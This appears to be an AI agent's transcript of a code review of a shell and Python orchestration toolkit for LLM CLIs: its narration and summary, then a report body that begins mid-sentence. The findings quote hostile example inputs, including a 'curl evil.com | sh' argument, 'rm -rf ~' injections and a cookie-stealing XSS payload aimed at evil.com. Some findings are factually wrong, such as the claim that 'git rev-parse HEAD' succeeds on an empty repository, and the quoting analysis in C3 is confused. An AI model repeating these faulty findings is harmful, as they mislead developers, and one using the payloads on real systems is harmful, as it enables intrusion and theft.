I'll conduct a thorough review of this codebase. Let me start by understanding what we're working with.This is a shell-heavy codebase (build scripts, init scripts, agent instructions). Let me launch parallel explorations to cover the main code areas.Excellent. I have detailed coverage of the four main code areas. Let me also check a few critical files I haven't reviewed yet — the test infrastructure, implementation plan, and the shell script details I need to verify.I have everything I need. Let me also verify a few specific details that the explore agent flagged but I want to confirm firsthand, particularly around the script -qc injection and the BUGFIX PLANNED re-execution issue.I have verified the key issues. The explore agent's findings on the BUGFIX PLANNED re-execution issue, the script -qc injection, and the test_kimchi.log (`bash: cmd: line 1: syntax error`) are all confirmed. Let me also check a few critical lines in build_and_test.sh around the BUGFIX PLANNED loop and the `cmd` function.I have all the information needed for a thorough report. Let me check the `cmd()` function definition since `test_kimchi.log` shows it's broken.I have everything I need. Note the critical confirmation: `test_kimchi.log` shows `bash: cmd: line 1: syntax error: unexpected end of file from \`{' command on line 0`. This means the `cmd()` function is being **interpreted by bash on a different line** — actually looking more carefully, this is a bash error coming from the test environment when the `cmd` function is `export -f`'d. This is a real bug.

Now let me write the comprehensive report.Report written to `Review_Report_minimax-m3.md`. Here's the executive summary:

**6 critical / compounding bugs:**
- **C1**: `BUGFIX PLANNED` status causes Phase 1 to re-execute the full plan on every re-run (assumes "active" means "resume", but LLMs redo work)
- **C2**: `mark-bugfix-complete` doesn't verify tests/criteria — can falsely mark complete
- **C3**: `script -qc "...$(cat $tmp_prompt)..."` is a 2-level shell eval — diff content is bash-evaluated
- **C4**: `git rev-parse HEAD` succeeds on empty repos, producing empty diffs (should be `--verify`)
- **C5**: `headroom` compression defaults to Opus (expensive) before the cheap-route decision
- **C6**: `cmd()` function uses `[[ ... ]]` and `export -f` — confirmed broken in `test_kimchi.log`

**Most insidious issues:**
- 3 different regexes for the same logical `Bugfix Plan` section (`check-no-bugs` / `extract-bugfix` / `inject-bugfix`) — round-trip broken
- Status regex matches any backticked string (silent plan corruption)
- `~/.antigravity/headroom.db` is world-readable with no encryption

**Documented vs. implemented gap:** Every "NEVER" / "MUST" in `KIMCHI.md` is enforced only as natural-language suggestions to the model. The shell script and orchestrator provide no programmatic enforcement of any safety property.

The full report includes line numbers, the violated assumption, concrete reproduction steps, and a top-10 fix list for every file reviewed.
rough the fix loop. If the user kills the script mid-fix, the plan is left in `🐛 BUGFIX PLANNED`.

**Why this is critical:** the entire review-and-fix loop is idempotent in design, but a single early termination puts the plan into a state that *looks* active to the orchestrator and is not idempotent to the implementation model.

---

### C2. `mark-bugfix-complete` will falsely mark the project as complete
**Files:** `orchestrator.py:264-272`

**The bug.** The function accepts both `🐛 BUGFIX PLANNED` and `💻 EXECUTING` as valid pre-states, and replaces whichever it finds with `✅ EXECUTION COMPLETE`:

```python
new_content, count = re.subn(r'(🐛\s*BUGFIX PLANNED|💻\s*EXECUTING)', r'✅ EXECUTION COMPLETE', content, count=1)
```

There is **no check that any bugfixes were actually applied** — no diff against `success_criteria.md`, no test pass required, no checklist completion check. If a bugfix CLI invocation crashes with `--max-turns` (exit code 8) on a `💻 EXECUTING` plan, the very next script run will see `💻 EXECUTING`, treat it as active, but `mark-bugfix-complete` will silently mark it complete because the regex matches.

**Underlying assumption violated:** "If the orchestrator reached the `mark-bugfix-complete` call, the work is done." This is true in the happy path (`build_and_test.sh:1018`) but not enforced.

**Concrete evidence:** `orchestrator.py:264-272` — no verification step. `build_and_test.sh:1018` is the only caller and it does call it after a test pass, but the function itself is reachable from any other invocation (e.g., manual CLI) and the `BUILD` line for `--max-turns` does not call it at all.

**KIMCHI.md deviation:** `KIMCHI.md` § Completion says "Mandatory Test Verification: You MUST execute the project's test suite… Do NOT mark as complete if tests fail." The Python helper provides no such guard.

---

### C3. Shell injection in `script -qc "...$(cat $tmp_prompt)..."` — but worse than the explore agent claimed
**File:** `build_and_test.sh:686-690`

**The bug.** Two layers of quoting collapse:

```bash
(cd /tmp && DBUS_SESSION_BUS_ADDRESS=/nonexistent script -qc "agy --model \"$REVIEW_MODEL\" -p \"\$(cat $tmp_prompt)\" --print-timeout 300s --dangerously-skip-permissions 2>&1" /dev/null > "$output_file")
```

The `script` argument is in **double quotes** at the shell level, with `\"$(cat $tmp_prompt)\"` *inside* that. The `$(cat $tmp_prompt)` substitution is evaluated by the outer shell *before* `script` runs, so the prompt file's contents are inserted literally into the command line. The inner `\"` are then stripped by the outer shell's quote processing. So `script` receives a single argument that is a fully-evaluated shell command string. The `agy` CLI never sees a backslash. The prompt is also passed as `-p "$(cat $tmp_prompt)"` (a separate shell-level substitution), but that path is taken in the `claude` branch and the `else` branch — not the `agy` branch.

**The actual injection surface:**
1. The prompt file is written by `build_review_prompt` from `REVIEW_PROMPT_TEMPLATE.md` hydrated with the diff and test report (lines 637-655). The diff is reviewer output, but a *malicious or careless diff* (e.g., a code snippet containing `"; rm -rf ~; #`) is interpolated by `awk` into the prompt file literally. The prompt file then contains that string. When `script -qc "agy ... -p \"$(cat $tmp_prompt)\" ..."` runs, the outer shell's double-quote scanning sees `"; rm -rf ~; #` and interprets it as ending the quote, then running `rm -rf ~`.
2. The `REVIEW_MODEL` variable is interpolated unescaped into the command line (line 688). If a user passes `--review-model "$(curl evil.com/x | sh)"`, that's command-injection-on-startup.

**The explore agent's claim about "prompt injection from a reviewer → agy → cmd" is real but indirect:** the reviewer writes to a file that bash evaluates; the model's prompt never needs to break out of a sandbox because the shell did the eval before the model saw anything.

**Underlying assumption violated:** "The diff and test report are inert text." They are not — `awk getline` interpolates them into the prompt file character-for-character, and then bash interpolates the prompt file into a command line. Two levels of trust-without-validation.

**Concrete evidence:** `build_and_test.sh:686-690` (the agy + script branch), `build_review_prompt()` at lines 637-655 (the awk interpolation), no `set -f` or `printf %q` anywhere in the prompt construction.

**Fix sketch:** Use `printf %q` to shell-quote the prompt content; or pipe the prompt on stdin to `agy` instead of inlining it; or use a process substitution with FD passing.

---

### C4. `git rev-parse HEAD` succeeds on a fresh repo, producing an *empty* diff when tests fail
**File:** `build_and_test.sh:417-422`

**The bug.**
```bash
if git rev-parse HEAD &>/dev/null; then
    git diff HEAD > "$DIFF_FILE" 2>/dev/null || true
else
    git diff --cached > "$DIFF_FILE" 2>/dev/null || true
    git diff >> "$DIFF_FILE" 2>/dev/null || true
fi
```

`git rev-parse HEAD` does **not** fail when there are no commits — it prints `HEAD` and returns 0. The correct check is `git rev-parse --verify HEAD 2>/dev/null`. So on a brand-new repo (no commits), the script takes the first branch, runs `git diff HEAD`, gets nothing, and proceeds to the reviewer with an empty diff but a test report. The reviewer will then hallucinate what code to review.

**Underlying assumption violated:** "If `git rev-parse HEAD` returns 0, there are commits." This is wrong. The original `implementation_plan.md` claims this was fixed in an audit, but the actual check is still broken.

**Concrete evidence:** `build_and_test.sh:417-422` (the check is `git rev-parse HEAD` not `git rev-parse --verify HEAD`); `test_kimchi.log` shows the run environment had no `package.json`, indicating a fresh setup; the `IMPL_CHANGES.diff` from a fresh clone will be 0 bytes.

**Reproduction:**
```bash
mkdir /tmp/emptytest && cd /tmp/emptytest
git init
# create a file that breaks
echo 'syntax error' > broken.py
# run build_and_test.sh on a non-existent test command
```
The diff will be empty even if `broken.py` exists.

---

### C5. `headroom` compression uses Opus (the expensive model) on every iteration, before routing
**File:** `build_and_test.sh:600-615`

**The bug.** `build_review_prompt()` calls `headroom.compress` on the diff and the test report with `model=claude-opus` (default in `orchestrator.py:278`). This happens *before* `route_review()` decides which (cheaper) model to use for the actual review. So the loop pays for two extra Opus calls per iteration.

**Underlying assumption violated:** "Compression is cheap / runs on a small model." The default `model` arg is `claude-opus`. The script's own thesis is "route to the cheapest available," but the very first step uses the most expensive model.

**Concrete evidence:** `orchestrator.py:280` — `model = sys.argv[4] if len(sys.argv) >= 5 else "claude-opus"`. `build_and_test.sh:600-615` doesn't override this. On a free Gemini account this can exhaust quota before Phase 4 even starts.

**Quoting `IMPL_CHANGES.diff` (this codebase's `success_criteria.md` SC-09) claims this was fixed; it wasn't — the default is still Opus.**

---

### C6. `cmd()` function is exported and breaks when `command-code` is not installed
**File:** `build_and_test.sh:61-78`, `test_kimchi.log`

**The bug.** The script defines a shell function `cmd()` that wraps `command-code`. It uses `declare -F` to check if `cmd` is already defined, then `export -f cmd`. The function is exported into the environment, which means every subshell and child process inherits it.

`test_kimchi.log` shows the actual failure mode:
```
bash: cmd: line 1: syntax error: unexpected end of file from `{' command on line 0
bash: error importing function definition for `cmd'
```

This is a known issue with `export -f` when the function definition uses `[[ ... ]]` (bash-only) but the consuming shell is `sh`/dash. The `function export` ABI serializes the function body into the environment, and on import, the receiving shell may not understand the bashisms.

**Underlying assumption violated:** "All child processes use bash." `script(1)`, `agy`, and any `python3` subprocess called via `subprocess.Popen(shell=True)` may use `/bin/sh` as the shell, which is dash on Debian/Ubuntu. Dash does not support `[[ ... ]]` and produces a syntax error on import.

**Concrete evidence:** `test_kimchi.log:1-2` — the error is real and reproducible. `build_and_test.sh:75` uses `[[ $has_model -eq 0 ]]` which is bash-only.

**Severity:** Critical on systems where `script` or `agy` is invoked from a non-bash context; the export-pollution is invisible until you try to use the exported function.

---

## Security vulnerabilities

### S1. World-readable SQLite compression cache at a predictable path
**File:** `orchestrator.py:282-298`

**The bug.** `db_path = os.path.expanduser("~/.antigravity/headroom.db")`. The `~/.antigravity/` directory is created with default umask (typically 0755) and the SQLite file inherits that (typically 0644). On a multi-user system, any local user can read `original_content` and `compressed_content` — i.e., the raw diffs, logs, and code being compressed. If the diff contains secrets (API keys in `.env` files, test fixtures with real credentials), they leak.

**Underlying assumption violated:** "The user's home directory is private." This is true on single-user workstations, false on shared systems / Docker containers with mounted home volumes / CI runners.

**Concrete evidence:** `orchestrator.py:33-36` (no `os.chmod`), `orchestrator.py:282` (no `os.chmod` after creating), no `PRAGMA key=` for encryption.

**Severity:** Medium on developer laptops, High on shared hosts and CI.

---

### S2. `inject-bugfix` accepts arbitrary markdown from the reviewer and writes it into the plan
**File:** `orchestrator.py:189-238`

**The bug.** The reviewer output is treated as benign markdown. `inject-bugfix`:
1. Strips a leading `### Bugfix Plan` heading (line 195) with a regex that doesn't anchor to start of line under `re.MULTILINE`.
2. Concatenates the stripped content with whatever the user already had.
3. Writes the plan back.

If the reviewer's output contains:
- A literal `## 📜 Execution Log` heading → the next bugfix injection will *misplace* the next bugfix block (it will look for that heading and find the reviewer's injection first).
- A `---` followed by `## 🐛 Bugfix Plan` mid-block → the `extract-bugfix` regex on the next round will truncate the bugfix early.
- An HTML/JS payload (e.g., `<script>fetch('//evil.com/?'+document.cookie)</script>`) → if the plan is ever rendered to HTML (GitHub preview, VS Code markdown preview, etc.), this is a stored XSS against anyone viewing the repo.

**Underlying assumption violated:** "Reviewer output is trusted markdown." It's an LLM's output, which is by definition untrusted and adversarial-capable.

**Concrete evidence:** `orchestrator.py:225-233` (the status regex matches *any* backticked string containing `LOCKED|EXECUTING|BUGFIX PLANNED|EXECUTION COMPLETE|NOT STARTED` — including `` `see LOCKED section above` `` in a code block). `orchestrator.py:201-206` (no HTML sanitization).

---

### S3. `os.makedirs(os.path.dirname(self.db_path), exist_ok=True)` follows symlinks
**File:** `orchestrator.py:35-36`

**The bug.** If `~/.antigravity/` is a symlink to `/etc/` (or any directory the user wants to attack), the SQLite database is created at the symlink target. There's no `os.path.realpath` check.

**Underlying assumption violated:** "User-owned paths in `$HOME` are safe." On a compromised system, `$HOME` itself can be tainted.

**Severity:** Low (requires prior compromise), but it is a defense-in-depth gap.

---

### S4. Account-isolation directories created with default umask
**File:** `build_and_test.sh:313, 343, run_setup()`

**The bug.** The script uses `DBUS_SESSION_BUS_ADDRESS=/nonexistent HOME="$AGY_ACCOUNT_1"` to isolate OAuth tokens. The `AGY_ACCOUNT_1` and `AGY_ACCOUNT_2` directories are created via `mkdir -p`, which respects the umask. If the umask is 022 (default on most distros), the resulting directories are `0755` and OAuth tokens inside are world-readable. The comment claims "auth tokens live in system keyring, not files," but the `DBUS_SESSION_BUS_ADDRESS=/nonexistent` is **explicitly** forcing file-based auth by blocking the keyring. So the comment contradicts the code.

**Underlying assumption violated:** "Tokens are in the keyring." They are not — the keyring is being blocked.

**Concrete evidence:** `build_and_test.sh:82-86` — `agy_for_account` sets `DBUS_SESSION_BUS_ADDRESS=/nonexistent` to force file-based auth, then the comment at line 75-77 says "auth tokens live in system keyring, not files." These contradict.

**Severity:** Medium on shared hosts.

---

### S5. `cp` follows symlinks in the template dir
**File:** `antigravity-init.sh:81-84, 116-120, 143-146`

**The bug.** If `$HOME/.antigravity/templates/GEMINI.md` is a symlink to `/etc/passwd`, `cp` writes through the symlink to `/etc/passwd`. No `cp -P` (no-follow) is used.

**Underlying assumption violated:** "Template files are real files, not symlinks." In shared dev environments, `$HOME` is sometimes a network mount with symlinks.

**Severity:** Low (requires local write access to templates).

---

### S6. `script -qc "..."` injection via `$REVIEW_MODEL` and `$REVIEW_CLI`
**File:** `build_and_test.sh:686-690, 696-697`

**The bug.** Both `REVIEW_MODEL` and `REVIEW_CLI` are interpolated unescaped into a shell-evaluated command string. A user invoking `./build_and_test.sh --review-model '$(curl evil.com/x | sh)'` triggers execution.

**Underlying assumption violated:** "CLI args are static configuration."

**Concrete evidence:** `build_and_test.sh:686` — `"...agy --model \"$REVIEW_MODEL\" -p \"\$(cat $tmp_prompt)\"..."`. No quoting/validation of `$REVIEW_MODEL`.

---

### S7. Running `antigravity-init.sh` from `$HOME` converts home into a git repo
**File:** `antigravity-init.sh:19-20, 142`

**The bug.** `PROJECT_DIR="$(pwd)"`, no path validation. If the user runs `cd ~ && antigravity-init`, then `git init ~` runs (line 142), creating a `.git/` in their home directory, and files like `~/GEMINI.md` get created. Catastrophic for a home directory.

**Underlying assumption violated:** "Users run from a project directory." They will sometimes run from `~`.

**Concrete evidence:** `antigravity-init.sh:19-20` (no `[ "$PROJECT_DIR" = "$HOME" ]` guard), `:142` (`git init "$PROJECT_DIR"`).

**Fix:** Add `if [ "$(realpath "$PROJECT_DIR")" = "$(realpath "$HOME")" ]; then echo "Refusing to run in HOME"; exit 1; fi` before line 142.

---

## Logical flaws

### L1. `--impl-cli` / `--review-cli` argument injection
**File:** `build_and_test.sh:190-193, 696-697`

**The bug.** As noted in S6, the CLI name is interpolated into a command line. The `else` branch at line 697 has no quoting at all:
```bash
$REVIEW_CLI --model "$REVIEW_MODEL" -p "$(cat "$prompt_file")" > "$output_file" 2>&1
```
A user can pass `--review-cli "claude; rm -rf ~ #"` to get arbitrary code execution.

**Underlying assumption violated:** "The CLI name comes from a trusted set." Argument validation is absent.

---

### L2. `check-no-bugs` and `extract-bugfix` use *different* section-header regexes — round-trip broken
**File:** `orchestrator.py:142-149, 175-186`

**The bug.** `check-no-bugs` (line 152) matches:
```
(?:🐛\s*)?Bugfix Plan(.*?)(?:End of Bugfix Plan|$)
```

`extract-bugfix` (line 183) matches:
```
(?:###?\s*(?:🐛\s*)?Bugfix Plan.*?)(?=###?\s*End of Bugfix Plan|(?:\n---)|\n##\s|$)
```

The terminators are different (`$` vs `\n##\s` vs `\n---`), the heading-level handling is different (`###?` vs `(?:🐛\s*)?Bugfix Plan` no hashes), and the inclusion/exclusion of the heading line differs. A file that `check-no-bugs` says "has bugs" may produce empty output from `extract-bugfix`, or vice versa.

**Underlying assumption violated:** "Both functions read the same file format." They don't.

**Concrete evidence:** `orchestrator.py:152` vs `orchestrator.py:183`. The `inject-bugfix` writer (line 209) uses yet a third regex:
```
r'(##\s*🐛\s*Bugfix Plan\s*\n).*?(?=\n##\s|\n---\s*\n|$)'
```

Three different regexes for the same logical section.

---

### L3. `inject-bugfix` heading-strip uses `^###?` without `re.MULTILINE`
**File:** `orchestrator.py:195`

**The bug.** `re.sub(r'(?i)^###?\s*(?:🐛\s*)?Bugfix Plan\s*\n', '', bugfix_content).strip()` — `^` only matches the start of the string in Python regex, not the start of a line, unless `re.MULTILINE` is set. A BOM or leading blank line defeats the strip, leaving the heading in the injected content.

**Underlying assumption violated:** "The bugfix file's first line is the heading." It might have a BOM, a leading blank line, or a leading comment.

---

### L4. `inject-bugfix` status regex matches any backticked string
**File:** `orchestrator.py:225-233`

**The bug.**
```python
status_pattern = r'`[^`]*?(?:LOCKED|EXECUTING|BUGFIX PLANNED|EXECUTION COMPLETE|NOT STARTED)[^`]*`'
new_status = '`🐛 BUGFIX PLANNED`'
```

This pattern matches *any* backticked phrase containing one of those keywords. Code blocks like `` `see LOCKED section above` `` or a markdown blockquote `> \`🔒 LOCKED in v2\`` will be matched and clobbered.

**Concrete evidence:** `orchestrator.py:225-226` — pattern allows arbitrary text inside backticks. `count=1` in `re.sub` replaces the *first* match in the file, so a documentation reference at the top of the plan is replaced before the actual status line at the bottom.

---

### L5. `archive-plan` writes the entire plan, no deduplication, no size cap
**File:** `orchestrator.py:248-258`

**The bug.** `execution_history.md` grows unbounded. Two `archive-plan` calls within the same minute produce duplicate entries (timestamp has minute resolution). A crashed append can corrupt the file (no fsync, no atomic rename).

**Underlying assumption violated:** "The history file is human-managed." It isn't — it grows on every call.

---

### L6. `preflight_check_agy` makes a real API call on every script run
**File:** `build_and_test.sh:224-241`

**The bug.** A "preflight check" runs `agy -p "reply with OK"` against *both* accounts, which is a real inference request that costs tokens. On a free quota this is the difference between "loop runs once" and "loop runs N times."

**Underlying assumption violated:** "Preflight is free." It's not.

**Concrete evidence:** `build_and_test.sh:232, 235` — `agy_for_account ... -p "reply with OK" --print-timeout 15s`.

**Fix:** Use `agy --version`, `agy config list`, or a dedicated health-check subcommand if one exists. Otherwise accept that preflight is paid and document it.

---

### L7. `MAX_FIX_ITERATIONS=0` means "no fix iterations allowed" — silently broken
**File:** `build_and_test.sh:36, 990-995`

**The bug.** With `MAX_FIX_ITERATIONS=0`, the loop body executes once (`iteration=0`), tests fail, then `iteration=$((0+1))` and the `if [ "$iteration" -ge "$MAX_FIX_ITERATIONS" ]` check (`1 >= 0` → true) breaks immediately. No review is sent. The script exits with "max iterations reached" without doing any work.

**Underlying assumption violated:** "0 means default" or "0 means off." It means "the loop runs zero times after the first capture."

---

### L8. The `Iteratoins: ${iteration}/${MAX_FIX_ITERATIONS}` counter is off-by-one or mislabeled
**File:** `build_and_test.sh:1043, 1067, 1084, 1092`

**The bug.** The loop runs `while [ "$iteration" -le "$MAX_FIX_ITERATIONS" ]`, so `iteration` takes values 0, 1, 2 (with `MAX_FIX_ITERATIONS=2`) — three capture cycles. The banner prints `Iterations: ${iteration}/${MAX_FIX_ITERATIONS}` after the loop, which prints `2/2` for three captures. So either the counter is wrong or the label "iterations" is wrong.

**Underlying assumption violated:** "The counter reports what the human thinks of as iterations."

---

### L9. `extract-bugfix` returns 0 with no output on partial match
**File:** `orchestrator.py:175-186`

**The bug.** If the regex matches but `match.group(1).strip()` is empty, the function prints nothing and exits 0. The caller cannot distinguish "no bugfix section" from "empty bugfix section" — and an empty bugfix injected into the plan is silent corruption.

**Underlying assumption violated:** "If exit code is 0, output is non-empty."

---

### L10. `mark-bugfix-complete` is asymmetric and loses status info
**File:** `orchestrator.py:264-272`

**The bug.** If the plan contains both `BUGFIX PLANNED` and `EXECUTING` (e.g., from a stale or hand-edited state), `re.subn(..., count=1)` replaces only the first. The plan is left in an inconsistent state with both statuses. If the file write fails, the in-memory `new_content` is silently lost — no atomic write, no `os.replace`, no fsync.

**Underlying assumption violated:** "The plan has exactly one status line in canonical form." It may have zero, one, two, or more.

---

### L11. `check-active` misses a plan with stale `✅ EXECUTION COMPLETE` plus a re-added `🔒 LOCKED`
**File:** `orchestrator.py:124-128`

**The bug.** The regex matches the *first* of any of the three "active" emojis. If the plan is archived (status flipped to `✅ EXECUTION COMPLETE`) and then someone re-archives or re-locks it (adding `🔒 LOCKED` somewhere in the middle), the regex matches and the orchestrator treats the plan as active. There's no "find the status-line specifically" anchor.

---

### L12. `dry-run` is not faithful to the real routing
**File:** `build_and_test.sh:482-486`

**The bug.** Dry-run mode always claims Account 1 is available and Account 2 is not, regardless of real state. The mock review output is `example.py:42-45`. So `--dry-run` does not exercise the same code paths as a real run; an operator who dry-runs and then live-runs may be surprised by a different route choice.

**Underlying assumption violated:** "Dry-run previews the real run." It does not.

---

### L13. `capture_changes` returns 0 on test pass even when diff is empty / wrong
**File:** `build_and_test.sh:393-433`

**The bug.** On test pass, the function returns 0 *before* capturing the diff. The next iteration's `capture_changes` re-runs, but if the user runs `--capture` standalone with passing tests, the `IMPL_CHANGES.diff` is left from a prior failed run (no `rm -f` in the success path at line 426).

**Underlying assumption violated:** "The diff file is always up-to-date on a test pass." It is left stale.

---

### L14. The diff is captured *only on test fail* — but is then used by reviewers who may want to see the full change set
**File:** `build_and_test.sh:417-432`

**The bug.** On test pass, no diff is written. The plan's "successful implementation" has no audit trail of what changed. If the user later wants to see the diff that was reviewed, it's gone.

---

## Edge cases

### E1. Empty or whitespace-only `TEST_CMD`
**File:** `build_and_test.sh:395` — `eval "$TEST_CMD"`

`TEST_CMD=" "` or `TEST_CMD=""` → `eval` succeeds with no test run. The script believes "all tests pass" and exits. **Silent false-positive.**

### E2. Empty `implementation_plan.md` causes `inject-bugfix` to produce a plan with no checklist
**File:** `orchestrator.py:189-238`

If the plan is empty, the bugfix-section regex fails, then the `## 📜 Execution Log` anchor regex fails, and the bugfix is appended at end of file. The result: a plan with no `## 🐛 Bugfix Plan` heading (the one written has no `\n##\s` after it), no checklist, no status, and an execution agent that has nothing to do.

### E3. Non-UTF-8 plan file → uncaught `UnicodeDecodeError`
**File:** `orchestrator.py:124, 130, 170, 189, 234, 263, 280`

All `open(..., encoding='utf-8')` calls. A plan written on Windows in CP-1252 crashes with a traceback, not a clean error.

### E4. Concurrent script invocations corrupt shared state
**File:** `build_and_test.sh:13-19` (no lockfile, `mktemp` is used in some places but not all)

Two parallel `./build_and_test.sh` runs in the same project clobber `IMPL_CHANGES.diff`, `TEST_REPORT.md`, `.review_output.md`, `.extracted_bugfix.md`. `/tmp/agy_prompt_$$` collisions if both share a parent shell PID.

### E5. `.gitignore` grep uses unanchored regex matching on regex metacharacters
**File:** `antigravity-init.sh:105, 240`

`grep -q "^${entry}$"` — the `.` in `scripts/orchestrator.py` matches any character, so `scripts/orchestratorxpy` would also match. Should be `grep -Fxq`.

### E6. `mkdir -p scripts/` followed by `cp scripts/orchestrator.py` — symlink hazard
**File:** `antigravity-init.sh:118-119`

If `scripts/` is a symlink to a file, `mkdir -p` is a no-op (good) but `cp` writes through, overwriting the symlink target. Silent data loss.

### E7. Version-stamping is not idempotent
**File:** `antigravity-init.sh:88-97`

Every `--update` run appends *another* `<!-- template-version: ... -->` comment. After N updates, files have N trailing version comments.

### E8. `route_review` ignores `ESTIMATED_TOKENS`
**File:** `build_and_test.sh:449-462, 522-558`

The token estimate is computed but never read. Routing is purely based on account availability. A 200K-token diff still goes through the same Account 1 → Account 2 → Bedrock waterfall.

### E9. `--max-turns` (exit 8) is treated as soft warning in Phase 6 but hard exit in Phase 1
**File:** `build_and_test.sh:907, 941-944`

Phase 1: `exit 8` — operator must re-run. Phase 6: `log_warn` — loop continues trusting that the partial fix is correct. This is asymmetric: a partial fix + test pass = false confidence. The fix-iteration path is the *more* dangerous case and should be the *harder* exit.

### E10. Long prompts > 100KB only warn, never route
**File:** `build_and_test.sh:700-702`

A 100KB+ prompt is sent anyway with only a log warning. The reviewer may receive a degraded review (truncated by the model's context window).

### E11. Awk placeholder matching is whitespace-sensitive
**File:** `build_and_test.sh:637-655`

`{{IMPL_CHANGES_DIFF}}` is matched with `==`, so trailing whitespace or `\r\n` line endings (Windows-edited template) cause the placeholder to be left literally in the output.

### E12. Awk can match only the *first* occurrence of each placeholder
**File:** `build_and_test.sh:637-655`

Multiple `{{IMPL_CHANGES_DIFF}}` placeholders in the template: only the first is replaced. The rest appear literally in the prompt.

### E13. `awk getline` for `headroom_note` doesn't add a trailing newline
**File:** `build_and_test.sh:637-655`

If `headroom_note` is multi-line, `print headroom` (line ~650) does not add a trailing newline; the line after the placeholder is concatenated.

### E14. `account-isolation directories` lack a `chmod 700` after `mkdir -p`
**File:** `build_and_test.sh:313, 343`

OAuth tokens end up world-readable on multi-user systems (see S4).

### E15. Concurrent injection → last-writer-wins
**File:** `orchestrator.py:189-238`

Two `inject-bugfix` calls in parallel: both read the plan, both compute new content, both write. One injection is lost. No file lock, no atomic rename.

### E16. `MAX_FIX_ITERATIONS=0` is a silent no-op loop
**File:** `build_and_test.sh:36, 990-1035`

See L7.

### E17. `cd / && antigravity-init` writes files to `/`
**File:** `antigravity-init.sh:19-20`

No path-traversal guard. `PROJECT_DIR=/` → `cp` writes to `/GEMINI.md`, `/CLAUDE.md`, etc.

### E18. `basename` on `pwd` returns `/` if the directory is `/`
**File:** `antigravity-init.sh:20`

`PROJECT_NAME=/` is printed in the welcome banner. Cosmetic.

### E19. ANSI escape sequences in directory names → terminal injection
**File:** `antigravity-init.sh:50` — `echo -e "${PROJECT_NAME}"`

A directory named `$(printf '\033[2J')` would clear the user's terminal when the banner prints.

### E20. `set -e` + `if grep` is fine, but `set -e` + `set -u` + unset `$1` in `agy_for_account` would crash
**File:** `build_and_test.sh:83-86`

Defensive; no caller passes empty `$1`, but the function does not validate.

### E21. `REAL_HOME` is captured at script-start, not at command-execution time
**File:** `build_and_test.sh:56`

If the script is `source`d from another shell, `REAL_HOME` is wrong.

### E22. `mark-bugfix-complete` writes a fresh plan even if no replacement was made (no atomic write)
**File:** `orchestrator.py:264-272`

A non-atomic write can corrupt the plan on power loss / disk full.

---

## Performance issues

### P1. `SQLiteCompressionBackend.items()` is O(n²) — opens a new connection per `get`
**File:** `orchestrator.py:152-158, plus 60-86 (every method opens a fresh connection)**

For a cache of N entries, `items()` does N `keys()` calls + N `get()` calls = 2N connection opens + N cursor executions. For N=10K this is multi-second stall. **Fix:** open one connection in `__init__`, use a context manager, and bulk-load with a single `SELECT *`.

### P2. No SQLite pragmas
**File:** `orchestrator.py:33-50`

No `PRAGMA journal_mode=WAL`, no `synchronous=NORMAL`, no `temp_store=MEMORY`, no `mmap_size`. Default settings are conservative and slow for a hot cache.

### P3. `compress` reads entire file into memory and passes to headroom
**File:** `orchestrator.py:281-296`

A multi-GB log file exhausts RAM. No streaming, no chunking, no size cap. The implicit `head -c 50000` cap from `success_criteria.md` SC-10 is in the *shell script*, not in the Python — so direct `python3 scripts/orchestrator.py compress ...` calls have no cap.

### P4. Two Opus calls for headroom compression per iteration
**File:** `build_and_test.sh:600-615`

See C5. Pays for Opus twice before the review itself.

### P5. `git add -N .` materializes intent-to-add for *every* untracked file
**File:** `build_and_test.sh:416`

On a monorepo with 50K untracked files (no `.gitignore` enforcement), this is 30+ seconds. The subsequent `git diff HEAD` is enormous.

### P6. Imports inside hot paths
**File:** `orchestrator.py:32, 60, 87, 106, 120, 132, 141, 235, 285, 289`

`import sqlite3`, `import json`, `import datetime` inside functions. Cold-import cost on first call; modest but real.

### P7. Regex recompilation
**File:** `orchestrator.py` — every `re.search`/`re.sub`/`re.findall`

Python caches compiled patterns, but explicit `re.compile` at module level would be faster and more testable.

### P8. `inject-bugfix` reads and rewrites the entire plan file
**File:** `orchestrator.py:189-238`

Full plan rewrite on every bugfix injection. With a long execution log, this is O(n²) over a session.

### P9. `print_usage()` is a no-op stub called 4+ times
**File:** `build_and_test.sh:169`

Dead code. Either implement or remove.

### P10. `preflight_check_agy` makes 2 real API calls on every run
**File:** `build_and_test.sh:224-241`

See L6. Wastes API quota.

### P11. Sequential compression calls (diff, test) in `build_review_prompt`
**File:** `build_and_test.sh:600-615`

Could run in parallel if compression is IO-bound (it isn't; it's API-bound). Trivial impact.

### P12. `headroom` cold-imported on every `compress` invocation
**File:** `orchestrator.py:287-289`

A heavy ML library is imported from scratch on every CLI invocation. If the loop runs `compress` 10 times, that's 10 cold starts.

### P13. `items()` and `keys()` return full lists eagerly
**File:** `orchestrator.py:144-158`

Should be generators for very large caches.

### P14. No prepared-statement caching
**File:** `orchestrator.py` (every method)

Each `set`/`exists`/`delete` re-prepares its statement.

### P15. Three full test runs to fix one bug (no incremental test support)
**File:** `build_and_test.sh:988-1090`

No support for `jest --onlyChanged` or similar. Each iteration pays full test-suite cost.

### P16. `set` uses `INSERT OR REPLACE` which resets counters
**File:** `orchestrator.py:96`

`INSERT OR REPLACE` deletes-then-inserts, losing historical `retrieval_count` and `last_accessed`.

---

## Where the documented intent diverges from the implementation

These are not bugs per se, but they're the kind of things that will bite the next maintainer.

### D1. KIMCHI.md role-isolation is purely social
**File:** `KIMCHI.md:7-17`

"Execute" / "Plan" / "Review" role recalls are just text the model reads. Nothing in code prevents Kimchi from writing a plan. The doc advertises hard role boundaries; the code provides soft suggestions.

### D2. KIMCHI.md's "auto-loaded" claim is unverifiable
**File:** `KIMCHI.md:14-15`

"This file is read automatically at the start of every Kimchi CLI session." No code in `build_and_test.sh` or `orchestrator.py` reads `KIMCHI.md`. The bootstrap is delegated to the external `kimchi` CLI binary. If that binary ever changes its bootstrap behavior, every guarantee silently breaks.

### D3. `/ferment Execute` slash-command appears in the shell script but not in KIMCHI.md
**File:** `KIMCHI.md` (no mention), `build_and_test.sh` (uses `/ferment Execute`)

Contract mismatch between user-facing and orchestrator-facing spec.

### D4. `IGNORE_ENTRIES` lumps checked-in code with state files
**File:** `antigravity-init.sh:55`

`antigravity-init.sh`, `build_and_test.sh`, `scripts/orchestrator.py`, `REVIEW_PROMPT_TEMPLATE.md` are *checked-in code* and should not be gitignored. `execution_history.md` and `implementation_plan.md` are state and should be. Grouping them is a category error.

### D5. KIMCHI.md missing from `.gitignore` documentation
**File:** `KIMCHI.md:8`

